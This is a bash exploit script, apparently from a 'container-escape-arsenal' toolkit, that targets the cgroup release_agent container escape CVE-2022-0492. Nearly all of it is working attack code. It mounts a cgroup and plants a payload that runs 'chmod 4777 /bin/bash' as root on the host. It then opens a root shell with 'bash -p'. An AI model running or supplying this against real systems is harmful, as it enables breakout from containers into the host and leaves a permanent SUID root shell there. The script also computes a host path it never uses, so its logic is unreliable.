#!/bin/bash
# =============================================================================
# cgroup_escape.sh - CVE-2022-0492 cgroup release_agent escape
# container-escape-arsenal v1.0.0
# Requires: SYS_ADMIN capability or privileged container
# =============================================================================

echo "[*] cgroup release_agent escape (CVE-2022-0492)"

# Check for required capabilities
if ! capsh --print 2>/dev/null | grep -q "cap_sys_admin"; then
    if [ ! -w /dev ]; then
        echo "[-] No CAP_SYS_ADMIN or privileged - aborting"
        exit 1
    fi
fi

PAYLOAD_HOST="/tmp/.cgroup_payload"
OUTPUT_HOST="/tmp/.cgroup_output"

# Determine host path from container
HOST_PATH=$(cat /etc/mtab 2>/dev/null | grep "overlay" | head -1 | awk '{print $1}' | sed 's/overlay//')

echo "[*] Mounting cgroup..."
mkdir -p /tmp/cgroup_escape
if ! mount -t cgroup -o rdma cgroup /tmp/cgroup_escape 2>/dev/null; then
    if ! mount -t cgroup2 none /tmp/cgroup_escape 2>/dev/null; then
        echo "[-] Cannot mount cgroup"
        exit 1
    fi
fi
echo "[+] cgroup mounted"

# Create child cgroup
mkdir -p /tmp/cgroup_escape/escape_child
echo "[+] Child cgroup created"

# Enable notification
echo 1 > /tmp/cgroup_escape/escape_child/notify_on_release

# Write payload - command to run on host
# This runs as root on HOST when last process leaves the cgroup
cat > "$PAYLOAD_HOST" << 'PAYLOAD_EOF'
#!/bin/sh
chmod 4777 /bin/bash
echo "pwned" > /tmp/escape_success
PAYLOAD_EOF
chmod +x "$PAYLOAD_HOST"

# Set release agent to our payload
echo "$PAYLOAD_HOST" > /tmp/cgroup_escape/release_agent
echo "[+] Release agent set to $PAYLOAD_HOST"

# Trigger by putting self in cgroup then leaving
echo $$ > /tmp/cgroup_escape/escape_child/cgroup.procs
echo "[+] Trigger sent - waiting..."
sleep 2

# Check result
if [ -f /tmp/escape_success ]; then
    echo "[+] Escape successful! /bin/bash is now SUID"
    /bin/bash -p
else
    echo "[-] Escape may have failed - check /tmp/escape_success"
    echo "[!] Try: ls -la /bin/bash"
fi

# Cleanup
umount /tmp/cgroup_escape 2>/dev/null
rm -rf /tmp/cgroup_escape
